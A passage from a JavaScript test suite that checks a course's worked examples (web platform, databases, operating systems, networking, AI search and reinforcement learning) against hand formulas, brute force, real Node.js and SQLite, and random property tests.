  { const tol = n => { let f = 0; while (n - (f + 1) >= Math.floor(n / 2) + 1) f++; return f; }; eq('fault tolerance by brute force: n = 1…9', [1, 2, 3, 4, 5, 6, 7, 8, 9].map(B.tolerate), [1, 2, 3, 4, 5, 6, 7, 8, 9].map(tol)); }
}

// --- Web platform: DOM and event order by hand, event-loop order from real Node.js child processes, specificity and flex/grid by hand formulas, cache age (RFC 9111) and CORS safelists by hand, HOL completion times by hand ---
{
  const G = id => VCS.content[id].G().verify, W = VCS.web, cp = require('child_process');
  const h = G('html-dom');
  eq('HTML recovery: li auto-closed, div closes p, stray </p> → empty p, void img/br; 13 nodes', [h.dom, h.nodes, h.log], ['<ul><li>One</li><li>Two</li></ul><p>Intro</p><div>Box</div><p></p><img src="a.png"><br>', 13, 5]);
  eq('event order: capture window, div#list → target button → bubble ul, body; stop in ul drops body', [h.events, h.stopped], [[[1, 'window'], [1, 'div#list'], [2, 'button'], [3, 'ul'], [3, 'body']], [[1, 'window'], [1, 'div#list'], [2, 'button'], [3, 'ul']]]);
  eq('DOMContentLoaded: classic 20+100+30+40, defer max(60,120)+30, async 60', [h.dcl, h.run], [[190, 150, 60], [120, 120, 120]]);
  const e = G('js-event-loop'), run = src => cp.execFileSync(process.execPath, ['-e', src]).toString().trim().split(/\s+/);
  eq('event-loop order equals real Node.js output', e.out, run(W.SRC.join('\n')));
  eq('B delayed 5 ms: order equals real Node.js output', e.variant, run(W.SRC.join('\n').replace("console.log('B'), 0)", "console.log('B'), 5)")));
  eq('frames blocked by a 120 ms task at 60 Hz', e.frames, Math.floor(120 / (1000 / 60)));
  const c = G('css-layout');
  eq('specificity by hand: button, .btn, #buy.btn, .btn.primary', c.spec, [[0, 0, 1], [0, 1, 0], [1, 1, 0], [0, 2, 0]]);
  eq('more specificity by hand', ['#nav .item a:hover', 'ul li.active', ':is(#a, .b) p', ':where(#a) p', 'a::before', 'input[type="text"]:not(.wide)', 'nav ul li a.active:hover', 'li:nth-child(2n+1)'].map(W.specificity), [[1, 2, 1], [0, 1, 2], [1, 0, 1], [0, 0, 1], [0, 0, 2], [0, 2, 1], [0, 2, 4], [0, 1, 1]]);
  eq('cascade winners: !important → inline → highest specificity', c.win, ['red', 'orange', 'green']);
  eq('box model: 300 + 40 + 10, 300 − 40 − 10', c.box, [350, 250]);
  { const r = x => Math.round(x * 100) / 100; eq('flex grow by hand: round 1 (175, 250, 175) clamps C to 150; round 2 shares 250 by 1:2', [c.grow, c.rounds], [[r(100 + 250 / 3), r(100 + 500 / 3), 150], 2]);
    eq('flex shrink by hand: overflow 100 × 300/500 and × 200/500', c.shrink, [300 - 60, 200 - 40]);
    eq('grid by hand: (800 − 200 − 40)/3', c.grid, [200, r(560 / 3), r(1120 / 3)]);
    const R = VCS.sd.rng(5); let ok = true; for (let t = 0; t < 200; t++) { const n = 2 + Math.floor(R() * 4), items = Array.from({ length: n }, () => ({ basis: 20 + Math.floor(R() * 100), grow: 1 + Math.floor(R() * 3), shrink: 1 + Math.floor(R() * 3) })), sum = items.reduce((s, i) => s + i.basis, 0), C = Math.floor(sum * (0.5 + R())); const got = W.flex(C, items).sizes; const want = C >= sum ? items.map(i => i.basis + (C - sum) * i.grow / items.reduce((s, j) => s + j.grow, 0)) : items.map(i => i.basis - (sum - C) * i.shrink * i.basis / items.reduce((s, j) => s + j.shrink * j.basis, 0)); if (got.some((g, k) => Math.abs(g - want[k]) > 0.011)) ok = false; }
    eq('200 random unconstrained flex rows match the closed-form grow / shrink formulas', ok, true); }
  const t = G('http-in-depth');
  eq('HOL by hand: HTTP/2 everything waits for the retransmit at 80 + 120; HTTP/3 per stream (css last packet 40 + 90)', [t.h2, t.h3], [{ css: 200, js: 200, img: 200 }, { css: 130, js: 200, img: 150 }]);
  eq('setup 2 RTT vs 1 RTT (80 ms) added', t.totals.map(x => [x.css, x.js, x.img]), [[290, 360, 310], [360, 360, 360], [210, 280, 230]]);
  eq('RFC 9111 age: max(1, 100 + 2) + 298 = 400; left 600 − 400, 3600 − 400; heuristic 10 % of 10 days', [t.age.current, t.left, t.heur], [400, [200, 3200], 86400]);
  eq('CORS safelists by hand: GET, form POST simple; JSON, Authorization, DELETE, X-Trace-Id preflight', t.pf, [false, false, true, true, true, true]);
  eq('credentialed CORS needs the exact origin', [W.corsAllowed('https://a.example', true, '*', 'true'), W.corsAllowed('https://a.example', true, 'https://a.example', 'true'), W.corsAllowed('https://a.example', false, '*')], [false, true, true]);
}

// --- Databases: window functions, GROUP BY / HAVING and NULL aggregates against real SQLite (node:sqlite in a child process), join-order DP against brute force over every left-deep order, join I/O and estimates by hand, isolation anomalies and MVCC visibility by hand, LSM trees against a plain Map over random workloads ---
{
  const G = id => VCS.content[id].G().verify, D = VCS.db, cp = require('child_process');
  const sqlite = sql => { const src = `const {DatabaseSync}=require('node:sqlite');const db=new DatabaseSync(':memory:');process.stdout.write(JSON.stringify(${JSON.stringify(sql)}.map(q=>{const st=db.prepare(q);return /^\\s*select|^\\s*with/i.test(q)?st.all():(st.run(),null);})))`; for (const flags of [[], ['--experimental-sqlite']]) { try { return JSON.parse(cp.execFileSync(process.execPath, flags.concat(['-e', src]), { stdio: ['ignore', 'pipe', 'ignore'] }).toString()); } catch (e) { /* try next */ } } return null; };
  const s = G('sql-window-functions');
  const setup = ['create table sales(id int, region text, rep text, month int, amount int)'].concat(D.SALES.map(r => `insert into sales values (${r.id}, '${r.region}', '${r.rep}', ${r.month}, ${r.amount})`), ['create table t(v int)', 'insert into t values (10)', 'insert into t values (NULL)', 'insert into t values (30)']);
  const out = sqlite(setup.concat([D.WINDOW_SQL.join('\n'), 'select rep, sum(amount) total from sales where month <= 3 group by rep order by total desc, rep', 'select rep, sum(amount) total from sales group by rep having sum(amount) >= 300', "select count(*) a, count(v) b, sum(v) c, avg(v) d, (select count(*) from t where v <> 10) e, (select count(*) from t where 5 not in (select v from t)) f from t"]));
  if (out) {
    const q = out.slice(-4);
    eq('window functions equal SQLite: ROW_NUMBER, RANK, DENSE_RANK, RANGE and ROWS running sums, LAG, 3-row moving AVG', s.rows, q[0].map(r => [r.id, r.row_number, r.rank, r.dense_rank, r.running, r.running_rows, r.lag, r.moving]));
    eq('GROUP BY totals and HAVING equal SQLite', [s.totals, s.kept], [q[1].map(r => [r.rep, r.total]), q[2].map(r => [r.rep, r.total])]);
    eq('NULL aggregates and NOT IN with NULL equal SQLite', s.nulls, [q[3][0].a, q[3][0].b, q[3][0].c, q[3][0].d, q[3][0].e, q[3][0].f]);
  } else eq('node:sqlite available for the SQL cross-check', null, 'sqlite');
  eq('ranks by hand for North 150,150,120,90,60: RANK 1,1,3,4,5 · DENSE 1,1,2,3,4', [3, 4, 1, 2, 5].map(id => s.rows.find(r => r[0] === id)).map(r => [r[2], r[3]]), [[1, 1], [1, 1], [3, 2], [4, 3], [5, 4]]);
  const qo = G('query-optimisation');
  eq('cardinalities by hand: 200·1e6/1e4, ×4 lines, ×0.1 books', qo.table.find(r => r[0] === 'CLOP')[1], 200 * 1e6 / 1e4 + 200 * 100 * 4 + 200 * 100 * 4 * 0.1);
  { const perms = a => a.length <= 1 ? [a] : a.flatMap((x, i) => perms(a.slice(0, i).concat(a.slice(i + 1))).map(p => [x].concat(p))); let ok = true;
    for (const cs of [0.001, 0.02, 0.05, 0.2, 0.5, 1]) for (const pd of [true, false]) { const brute = Math.min(...perms(['C', 'O', 'L', 'P']).map(o => D.costOrder(o, pd, cs).cost)), dp = D.dpLeftDeep(pd, cs); if (Math.abs(brute - dp.cost) > 1e-6 || D.costOrder(dp.order, pd, cs).cost !== dp.cost) ok = false; }
    eq('DP join order equals brute force over all 24 left-deep orders (6 selectivities × pushdown on/off)', ok, true); }
  eq('written order by hand: 4e6 ×3 without pushdown; 4e6 + 8e4 + 8e3 with', qo.naive, [12e6, 4e6 + 8e4 + 8e3]);
  eq('join I/O by hand: M+MN, M+⌈M/100⌉N, N+⌈N/100⌉M, 3(M+N), 5(M+N)', qo.jc, [1000 + 1000 * 500, 1000 + 10 * 500, 500 + 5 * 1000, 4500, 7500]);
  close('index crossover (10000 − 3)/1e6', qo.cross, 9997 / 1e6, 1e-9);
  eq('misestimate by hand: 100 + 4·rows vs 3·10100', [D.planChoice(200).pick, D.planChoice(200000).inl, D.planChoice(200000).hash], ['index nested loop', 100 + 800000, 30300]);
  const mv = G('mvcc-isolation');
  eq('anomaly matrix: RU all four, RC non-repeatable + lost + skew, SI write skew only, SER none', mv.matrix, [[true, true, true, true], [false, true, true, true], [false, false, false, true], [false, false, false, false]]);
  eq('lost update by hand: 100+20 overwrites; SI keeps first committer 100+10', mv.lost, [120, 110]);
  eq('write skew: SI leaves 0 on call, SSI aborts T2 leaving 1', mv.skew, [0, 1]);
  eq('visibility by hand: deleter 105 active → old version; committed → new', mv.vis, [100, 80]);
  eq('visibility: creator aborted / in progress → nothing visible', [D.visibleVersion([{ val: 1, xmin: 7, xmax: null }], { xmax: 9, active: [], committed: [] }), D.visibleVersion([{ val: 1, xmin: 7, xmax: null }], { xmax: 9, active: [7], committed: [7] }), D.visibleVersion([{ val: 1, xmin: 7, xmax: null }], { xmax: 7, active: [], committed: [7] })], [null, null, null]);
  const ls = G('lsm-trees');
  eq('LSM lookups match a map (both strategies)', ls.ok, [30, 30]);
  close('Bloom FP formula (1 − e^−0.7)^7', ls.fp, Math.pow(1 - Math.exp(-0.7), 7), 1e-5);
  { let ok = true, fewer = true, waOk = true;
    for (let seed = 1; seed <= 40; seed++) { const R = VCS.sd.rng(seed * 7), n = 50 + Math.floor(R() * 250), ks = 5 + Math.floor(R() * 60), ops = []; for (let i = 0; i < n; i++) { const k = 'k' + Math.floor(R() * ks); ops.push(R() < 0.2 ? ['del', k] : ['put', k, i]); }
      const m = new Map(); ops.forEach(([o, k, v]) => m.set(k, o === 'del' ? undefined : v));
      for (const st of ['leveled', 'tiered']) { const t = D.lsm(ops, { strategy: st, memCap: 2 + Math.floor(R() * 6) }); if (t.written !== t.events.reduce((x, e) => x + e[1], 0) || t.written > t.userBytes * 12) waOk = false; let pf = 0, pn = 0;
        for (let i = 0; i < ks + 5; i++) { const k = 'k' + i, a = t.get(k), b = t.get(k, false), want = m.get(k), got = a.v === null ? undefined : a.v, got2 = b.v === null ? undefined : b.v; if (got !== want || got2 !== want) ok = false; pf += a.probes; pn += b.probes; }
        if (pf > pn) fewer = false; } }
    eq('LSM equals a Map on 80 random workloads (puts, deletes, 2–7 entry memtables, Bloom on and off)', ok, true);
    eq('Bloom filters never increase runs searched; bytes written = sum of flush and compaction outputs', [fewer, waOk], [true, true]); }
  { const keys = Array.from({ length: 10000 }, (_, i) => 'key' + i), bf = D.bloom(keys, 10); let fn = 0, fp = 0; keys.forEach(k => { if (!bf.has(k)) fn++; }); for (let i = 0; i < 20000; i++) if (bf.has('miss' + i)) fp++;
    eq('Bloom filter: no false negatives over 10 000 keys', fn, 0); close('Bloom empirical FP within 0.4–1.4% (theory 0.82%)', fp / 20000, 0.009, 0.005); }
}

// --- Operating systems: fork counts from a closed-form true/false recurrence, disk-arm totals from sweep formulas and hand sums, inode capacity and offsets by formula, a reference model for links, and journal atomicity at every crash point ---
{
  const G = id => VCS.content[id].G().verify, O = VCS.osk;
  const pt = G('processes-threads');
  const cnt = e => { if (e === 'fork') return { t: 1, f: 1 }; const a = cnt(e.a), b = cnt(e.b); return e.op === '&&' ? { t: a.t * b.t, f: a.f + a.t * b.f } : { t: a.t + a.f * b.t, f: a.f * b.f }; };
  const total = prog => prog.split(';').map(s => s.trim()).filter(Boolean).reduce((n, s) => { const c = cnt(O.parseExpr(s)); return n * (c.t + c.f); }, 1);
  eq('fork counts by hand: 2³, 5, 2·5·2', pt.counts, [8, 5, 20]);
  eq('fork() || fork() and fork() && fork() both give 3', pt.extra, [3, 3]);
  { const R = VCS.sd.rng(8); let ok = true; const gen = d => d > 2 || R() < 0.35 ? 'fork()' : `(${gen(d + 1)} ${R() < 0.5 ? '&&' : '||'} ${gen(d + 1)})`;
    for (let k = 0; k < 150; k++) { const prog = Array.from({ length: 1 + Math.floor(R() * 3) }, () => gen(0)).join('; ') + ';'; if (O.runForks(prog).total !== total(prog)) ok = false; }
    eq('150 random fork programs: interpreter equals the short-circuit recurrence', ok, true); }
  close('switch overhead 1/(1 + 0.1)', pt.util[1], 1 / 1.1, 1e-6);
  eq('state trace uses only legal transitions', O.LIFE.slice(1).every((s, k) => O.legal(O.LIFE[k][1], s[1])), true);
  const ds = G('disk-scheduling');
  eq('disk totals toward 0 by hand: FCFS 640, SSTF 236, SCAN 53 + 183, C-SCAN 53 + 199 + 134, LOOK 39 + 169, C-LOOK 39 + 169 + 118', ds.down, [640, 236, 236, 386, 208, 326]);
  eq('toward 199 by hand: SCAN 146 + 185, C-SCAN 146 + 199 + 37, LOOK 130 + 169, C-LOOK 130 + 169 + 23', ds.up.slice(2), [331, 382, 299, 322]);
  { const R = VCS.sd.rng(31); let ok = true, sstf = true;
    for (let k = 0; k < 300; k++) { const n = 2 + Math.floor(R() * 10), set = new Set(); while (set.size < n) set.add(Math.floor(R() * 200)); const q = [...set]; let h; do { h = Math.floor(R() * 200); } while (set.has(h)); const lo = q.filter(r => r < h), hi = q.filter(r => r > h); if (!lo.length || !hi.length) continue;
      const mnL = Math.min(...lo), mxH = Math.max(...hi), mnH = Math.min(...hi), mxL = Math.max(...lo), T = a => O.diskSchedule(a, q, h, 'down').total, U = a => O.diskSchedule(a, q, h, 'up').total;
      if (T('SCAN') !== h + mxH || T('LOOK') !== (h - mnL) + (mxH - mnL) || T('C-SCAN') !== h + 199 + (199 - mnH) || T('C-LOOK') !== (h - mnL) + (mxH - mnL) + (mxH - mnH)) ok = false;
      if (U('SCAN') !== (199 - h) + (199 - mnL) || U('LOOK') !== (mxH - h) + (mxH - mnL) || U('C-SCAN') !== (199 - h) + 199 + mxL || U('C-LOOK') !== (mxH - h) + (mxH - mnL) + (mxL - mnL)) ok = false;
      const p = O.diskSchedule('SSTF', q, h).path; for (let j = 1; j < p.length; j++) { const rest = q.filter(r => !p.slice(1, j).includes(r)); if (Math.abs(p[j] - p[j - 1]) !== Math.min(...rest.map(r => Math.abs(r - p[j - 1])))) sstf = false; }
      if (O.diskSchedule('FCFS', q, h).total !== q.reduce((s, r, i) => s + Math.abs(r - (i ? q[i - 1] : h)), 0)) ok = false; }
    eq('random queues: SCAN/LOOK/C-SCAN/C-LOOK totals equal the sweep formulas in both directions; FCFS equals the sum', ok, true);
    eq('SSTF always moves to a nearest remaining request', sstf, true); }
  close('access time 4 + 30000/7200 + 4/1024/200·1000', ds.at, 4 + 30000 / 7200 + 4 / 1024 / 200 * 1000, 1e-3);
  const fs = G('file-systems');
  eq('max file size (12 + 1024 + 1024² + 1024³) × 4096', fs.max, (12 + 1024 + 1024 ** 2 + 1024 ** 3) * 4096);
  eq('offsets by hand: 20 KB direct #5, 1 MB single #244, 5 MB double #1268−1024, 5 GB triple', fs.offs, [['direct', 1, 5], ['single indirect', 2, 256 - 12], ['double indirect', 3, 1280 - 12 - 1024], ['triple indirect', 4, 5 * 262144 - 12 - 1024 - 1048576]]);
  { const bm = O.blockMap(1024, 4, 10); eq('1 KB blocks, 10 direct: single and double capacity 10 + 256 + 65 536 blocks', bm.cap.slice(0, 3).reduce((a, b) => a + b, 0), 65802); }
  eq('path lookup 1 + 2 × 3; hard link survives with count 1; symlink dangles', [fs.lookup, fs.hard, fs.links, fs.soft], [7, 'draft v1', 1, 'ENOENT']);
  { const R = VCS.sd.rng(77); let ok = true;
    for (let run = 0; run < 30; run++) { const F = O.makeFS(); ['/a', '/b'].forEach(d => F.mkdir(d)); const ref = new Map(), objs = []; let id = 0; const names = ['/a/x', '/a/y', '/b/x', '/b/z', '/a/w'];
      for (let k = 0; k < 60; k++) { const op = R(), n = names[Math.floor(R() * names.length)], m = names[Math.floor(R() * names.length)];
        if (op < 0.3) { const e = F.touch(n, 'v' + k); if (!ref.has(n)) { const o = { id: id++, data: 'v' + k }; ref.set(n, o); } else if (e !== 'EEXIST') ok = false; }
        else if (op < 0.55) { const e = F.link(n, m); if (ref.has(n) && !ref.has(m)) ref.set(m, ref.get(n)); else if (typeof e === 'number') ok = false; }
        else if (op < 0.8) { F.unlink(n); ref.delete(n); }
        else if (ref.has(n)) { F.write(n, 'w' + k); ref.get(n).data = 'w' + k; }
        for (const nm of names) { const want = ref.has(nm) ? ref.get(nm).data : 'ENOENT'; if (F.read(nm) !== want) ok = false; if (ref.has(nm) && F.stat(nm).links !== [...ref.values()].filter(o => o === ref.get(nm)).length) ok = false; } } }
    eq('30 random runs of touch/link/unlink/write: contents and link counts match a reference model', ok, true); }
  eq('no journal: crash after 1–2 of 3 writes is inconsistent', fs.crashN.map(c => c[1]), ['MIXED', 'MIXED', 'new']);
  eq('journal: every crash point recovers to all-old or all-new (commit is step 4)', [1, 2, 3, 4, 5, 6, 7, 8].map(c => O.journalRun(c).state), ['old', 'old', 'old', 'new', 'new', 'new', 'new', 'new']);
}

// --- Networks: Internet checksum against an independent mod-65535 formula and the RFC 1071 example, TCP sequence/ACK invariants over random loss patterns, window throughput by hand, DHCP timers by hand, NAT table invariants over random flows ---
{
  const G = id => VCS.content[id].G().verify, N = VCS.tnet;
  const t = G('tcp-udp');
  eq('RFC 1071 example: checksum 0x220d', t.rfc, 0x220d);
  { const R = VCS.sd.rng(12); let ok = true, verify = true; const alt = ws => { const s = ws.reduce((a, b) => a + b, 0); const f = s === 0 ? 0 : (s % 0xffff === 0 ? 0xffff : s % 0xffff); return 0xffff - f; };
    for (let k = 0; k < 300; k++) { const ws = Array.from({ length: 1 + Math.floor(R() * 40) }, () => Math.floor(R() * 65536)); const c = N.checksum(ws); if (c !== alt(ws)) ok = false; if (N.inetSum(ws.concat([c])) !== 0xffff && ws.some(w => w)) verify = false; }
    eq('300 random word arrays: checksum equals 0xffff − (sum mod 0xffff), and data + checksum sums to 0xffff', [ok, verify], [true, true]); }
  { const w = [0xc0a8, 0x010a, 0xc633, 0x6407, 0x0011, 11, 51000, 53, 11, 0, 0x4869, 0x2100], s = w.reduce((a, b) => a + b, 0); eq('UDP “Hi!” checksum by hand: pseudo-header + header + data', t.udp, [11, 0xffff - (s % 0xffff)]); }
  eq('handshake by hand: SYN x, SYN+ACK y / x+1, ACK y+1', t.hs, [['SYN', 1000, null], ['SYN+ACK', 5000, 1001], ['ACK', 1001, 5001]]);
  eq('ACKs: 1001 + 1000, + 500, then FIN + 1', t.acks, [2001, 2501, 2502]);
  eq('segment 2 lost: ACK stalls at 1501, jumps to 2001 after the resend, then 2501', t.lossAcks, [1501, 2001, 2501, 2502]);
  eq('close: FIN 2501 → ACK 2502, FIN 5001 → ACK 5002', t.close, [['FIN+ACK', 2501, 5001], ['ACK', 5001, 2502], ['FIN+ACK', 5001, 2502], ['ACK', 2502, 5002]]);
  { const R = VCS.sd.rng(5); let ok = true;
    for (let k = 0; k < 200; k++) { const bytes = 100 + Math.floor(R() * 5000), mss = 100 + Math.floor(R() * 900), rwnd = mss * (1 + Math.floor(R() * 4)), isnC = Math.floor(R() * 1e6), lose = Array.from({ length: Math.floor(R() * 5) }, () => 1 + Math.floor(R() * 12)); const r = N.tcpRun({ bytes, mss, rwnd, isnC, isnS: 77, lose });
      const acks = r.ev.filter(e => e.from === 'S' && e.flags === 'ACK').map(e => e.ack); if (r.finalAck !== isnC + 1 + bytes || acks.some((a, i) => i && a < acks[i - 1])) ok = false;
      const data = r.ev.filter(e => e.flags === 'ACK+data'); if (data.some(e => e.len > mss || e.seq < isnC + 1 || e.seq + e.len > isnC + 1 + bytes)) ok = false;
      const lostCount = data.filter(e => e.lost).length; if (r.retx > lostCount || (lostCount > 0 && r.retx === 0)) ok = false; }
    eq('200 random transfers with loss: final ACK = ISN + 1 + bytes, ACKs never decrease, segments ≤ MSS, retransmissions ≤ losses', ok, true); }
  close('window limit 65 535 × 8 / 0.1 s', t.tput, 5242800, 1e-6);
  eq('BDP 100 Mbit/s × 50 ms', N.bdp(100, 50), 625000);
  const d = G('dhcp-arp-nat');
  eq('DHCP: first pool address; T1 = 0.5, T2 = 0.875 of 86 400 s', [d.ip, d.timers], ['192.168.1.100', [43200, 75600]]);
  eq('ARP: request, reply, then cache hit', d.arp, ['ARP request', 'ARP reply', 'cache hit']);
  eq('NAT table: 3 mappings for 4 flows (one reused), reply to :40001 → .101:51000, stray dropped', [d.table, d.back, d.stray], [[['TCP 192.168.1.100:51000', 40000], ['TCP 192.168.1.101:51000', 40001], ['TCP 192.168.1.100:51001', 40002]], { dst: '192.168.1.101', dport: 51000 }, null]);
  { const R = VCS.sd.rng(9); let ok = true;
    for (let run = 0; run < 40; run++) { const X = N.nat({ firstPort: 1024 + Math.floor(R() * 50000) }), seen = new Map();
      for (let k = 0; k < 80; k++) { const src = `10.0.0.${1 + Math.floor(R() * 6)}`, sp = 50000 + Math.floor(R() * 5), o = X.out(src, sp, '198.51.100.7', 443), key = `${src}:${sp}`; if (seen.has(key) && seen.get(key) !== o.sport) ok = false; seen.set(key, o.sport); if (o.src !== X.pub) ok = false; }
      const ports = [...seen.values()]; if (new Set(ports).size !== ports.length) ok = false;
      for (const [key, p] of seen) { const back = X.inn('198.51.100.7', 443, p); if (!back || `${back.dst}:${back.dport}` !== key) ok = false; }
      if (X.inn('192.0.2.1', 1, 9) !== null) ok = false; }
    eq('40 random NAT runs: one stable public port per inside socket, ports unique, every reply maps back, unmapped dropped', ok, true); }
}

// --- AI search: minimax and alpha-beta on random trees, the Knuth–Moore best case with distinct leaves, tic-tac-toe counts and values against an independent negamax, CSP solvers against brute force with MAC ⊆ FC ⊆ plain node counts, 8-queens h against brute force, local-search invariants and the 92 solutions ---
{
  const G = id => VCS.content[id].G().verify, A = VCS.srch;
  const a = G('adversarial-search');
  eq('demo tree: MIN values 6, 7, 4 and root 7; alpha-beta agrees', [a.mins, a.root, a.abv], [[6, 7, 4], 7, 7]);
  eq('leaves evaluated: given 17, best-first 11 (= Knuth–Moore), worst-first 27', [a.leaves, a.km], [[17, 11, 27], 11]);
  eq('cuts in the given order', a.cuts, [[[0, 1], 1], [[0, 2], 1], [[1, 2], 2], [[2], 2]]);
  { const R = A.rng(21); let same = true, km = true, bound = true;
    for (let k = 0; k < 300; k++) { const b = 2 + Math.floor(R() * 3), d = 2 + Math.floor(R() * 4), T = A.randomTree(R, b, d, -9, 9), r = A.alphabeta(T); if (r.value !== A.minimax(T)) same = false; if (r.leaves > Math.pow(b, d)) bound = false;
      const n = Math.pow(b, d), perm = Array.from({ length: n }, (_, i) => i); for (let i = n - 1; i > 0; i--) { const j = Math.floor(R() * (i + 1)); [perm[i], perm[j]] = [perm[j], perm[i]]; }
      const D = A.build(perm, b), best = A.alphabeta(A.order(D, 'best')); if (best.leaves !== A.knuthMoore(b, d) || best.value !== A.minimax(D)) km = false; }
    eq('300 random trees: alpha-beta value = minimax, leaves ≤ bᵈ; with distinct leaves and perfect ordering, leaves = b^⌈d/2⌉ + b^⌊d/2⌋ − 1', [same, bound, km], [true, true, true]); }
  eq('tic-tac-toe: 255 168 games, 549 946 nodes, X 131 184, O 77 904, draws 46 080', a.ttt, [255168, 549946, 131184, 77904, 46080]);
  eq('tic-tac-toe value 0 by minimax and alpha-beta', [a.tttv[0], a.tttv[1]], [0, 0]);
  { const R = A.rng(4); let ok = true; const neg = (b, t) => { const w = A.winner(b); if (w) return w * t; if (!b.includes(0)) return 0; let v = -2; for (let i = 0; i < 9; i++) if (!b[i]) { b[i] = t; v = Math.max(v, -neg(b, -t)); b[i] = 0; } return v; };
    for (let k = 0; k < 40; k++) { const b = Array(9).fill(0); let t = 1; const m = Math.floor(R() * 5); for (let j = 0; j < m; j++) { const e = b.map((v, i) => v ? -1 : i).filter(i => i >= 0); b[e[Math.floor(R() * e.length)]] = t; t = -t; } if (A.winner(b)) continue; const r = A.tttBest(b, t); if (r.value !== neg(b.slice(), t) * t) ok = false; }
    eq('40 random tic-tac-toe positions: alpha-beta best-move value = independent negamax', ok, true); }
  eq('expectimax risky 5 vs minimax safe 4', a.exp, [5, 4]);
  close('UCB1(6, 10, 30) = 0.6 + √2·√(ln 30 / 10)', a.ucb, 0.6 + Math.SQRT2 * Math.sqrt(Math.log(30) / 10), 1e-12);
  const c = G('constraint-satisfaction');
  eq('map, 3 colours: [found, assignments, backtracks] plain / FC / MAC / FC+MRV+degree+LCV', c.counts, [[true, 20, 13], [true, 12, 5], [true, 10, 3], [true, 7, 0]]);
  eq('first dead end of plain backtracking', c.first, ['N=red', 'S=red', 'E=green', 'NE=blue', 'W=green', 'SW=blue']);
  eq('forward checking rejects NE = blue (C wiped out)', c.fc, [['N', 'red', true], ['S', 'red', true], ['E', 'green', true], ['NE', 'blue', false]]);
  eq('heuristic solution is a valid colouring with C first', [A.validColouring(A.MAP, c.sol), c.sol.C], [true, 'red']);
  eq('AC-3 after C = red: 6 revisions, rim domains {green, blue}', [c.ac[0], c.ac[1], A.MAP.vars.filter(v => v !== 'C').every(v => JSON.stringify(c.ac[2][v]) === '["green","blue"]')], [true, 6, true]);
  eq('2 colours: no solution; 4 colours: no backtracking', [c.two, c.four], [false, [true, 0]]);
  { const R = A.rng(8); let agree = true, valid = true, nest = true;
    for (let k = 0; k < 150; k++) { const n = 4 + Math.floor(R() * 5), g = A.randomGraph(R, n, 0.3 + R() * 0.4), K = 2 + Math.floor(R() * 3), truth = A.bruteColourable(g, K);
      const rs = [{}, { inference: 'fc' }, { inference: 'mac' }, { inference: 'mac', mrv: true, degree: true, lcv: true }].map(o => A.solve(g, K, o));
      rs.forEach(r => { if (r.found !== truth) agree = false; if (r.found && !A.validColouring(g, r.solution)) valid = false; });
      if (!(rs[2].assigns <= rs[1].assigns && rs[1].assigns <= rs[0].assigns)) nest = false; }
    eq('150 random graphs: every solver agrees with brute force, solutions valid, nodes MAC ≤ FC ≤ plain', [agree, valid, nest], [true, true, true]); }
  { const R = A.rng(6); let ok = true; for (let k = 0; k < 40; k++) { const n = 4 + Math.floor(R() * 3), g = A.randomGraph(R, n, 0.5), d = {}; g.vars.forEach(v => d[v] = ['a', 'b', 'c'].filter(() => R() < 0.8)); const r = A.ac3(g, d);
      if (r.ok) g.edges.forEach(([x, y]) => { [[x, y], [y, x]].forEach(([p, q]) => { if (r.dom[p].some(vp => !r.dom[q].some(vq => vq !== vp))) ok = false; }); }); g.vars.forEach(v => { if (r.dom[v].some(x => !d[v].includes(x))) ok = false; }); }
    eq('AC-3 on random problems: result is arc consistent and only removes values', ok, true); }
  const l = G('local-search-genetic-algorithms');
  eq('start h = 13; best neighbour 8; climb 13 → 8 → 5 → 3 → 2 → 1, stuck', [l.h0, l.bestN, l.path, l.stuck], [13, 8, [13, 8, 5, 3, 2, 1], [false, 1]]);
  eq('1 000 starts solved: 135 plain, 951 with 100 sideways moves', l.rates, [135, 951]);
  eq('sideways 37 steps; annealing solves at 432 with 40 uphill; GA generation 36 with a true solution; 9 of 10 seeds', [l.sw, l.an, l.ga, l.gaBest, l.seeds], [[true, 37], [true, 432, 40], [true, 36], 0, 9]);
  eq('N-queens solution counts n = 4…8', [4, 5, 6, 7, 8].map(n => A.countQueens(n)), [2, 10, 4, 40, 92]);
  close('annealing acceptance e^(−1/2)', l.p[0], Math.exp(-0.5), 1e-12);
  { const R = A.rng(15); let hOk = true, climb = true, ga = true;
    for (let k = 0; k < 200; k++) { const s = A.randState(R); let h = 0; for (let i = 0; i < 8; i++) for (let j = 0; j < 8; j++) if (i < j && (s[i] === s[j] || s[i] - s[j] === j - i || s[j] - s[i] === j - i)) h++; if (A.attacks(s) !== h) hOk = false;
      const r = A.hillClimb(s, R, 20); r.path.forEach((p, i) => { if (i && (p.h > r.path[i - 1].h || p.s.filter((v, c) => v !== r.path[i - 1].s[c]).length !== 1 || A.attacks(p.s) !== p.h)) climb = false; }); }
    for (let sd = 1; sd <= 5; sd++) { const g = A.genetic(sd, { maxGen: 80 }); g.hist.forEach((q, i) => { if (i && q.best < g.hist[i - 1].best) ga = false; if (A.fitness(q.s) !== q.best) ga = false; }); }
    eq('h matches a brute-force pair count; hill-climbing steps move one queen and never raise h; GA best fitness never drops (elitism)', [hOk, climb, ga], [true, true, true]); }
}

// --- Probabilistic AI: Q* against BFS shortest paths, Q-learning reaching the optimum, SARSA's safer path; Bayesian-network posteriors against an independent joint enumeration, variable elimination and d-separation against numeric independence on random networks, sampling accuracy; EM responsibilities, monotone log-likelihood, the k = 1 closed form and BIC ---
{
  const G = id => VCS.content[id].G().verify, P = VCS.pai;
  const r = G('reinforcement-learning'), g = P.GRID;
  { const dist = {}, key = (a, b) => a + ',' + b, q = [g.goal]; dist[key(...g.goal)] = 0;
    while (q.length) { const [a, b] = q.shift(); for (const [da, db] of P.ACTS) { const na = a + da, nb = b + db; if (na < 0 || nb < 0 || na >= g.rows || nb >= g.cols || P.isLedge(g, na, nb) || key(na, nb) in dist) continue; dist[key(na, nb)] = dist[key(a, b)] + 1; q.push([na, nb]); } }
    const Q = P.qStar(); let ok = true;
    for (let a = 0; a < g.rows; a++) for (let b = 0; b < g.cols; b++) { if (P.isLedge(g, a, b) || (a === g.goal[0] && b === g.goal[1])) continue; for (let k = 0; k < 4; k++) { const m = P.move(g, [a, b], k), want = m.r + (m.done ? 0 : -dist[key(...m.s)]); if (Math.abs(Q[a * g.cols + b][k] - want) > 1e-9) ok = false; } }
    eq('Q* from value iteration = step reward − BFS distance to the goal, for every state and action', ok, true); }
  eq('Q* at the start: up −8, right −58 (fall), down −9, left −9', r.qs, [-8, -58, -9, -9]);
  eq('Q-learning (seed 2) greedy path reaches the goal with the optimal return −8; SARSA −10', [r.qPath, r.qDone, r.sPath], [-8, true, -10]);
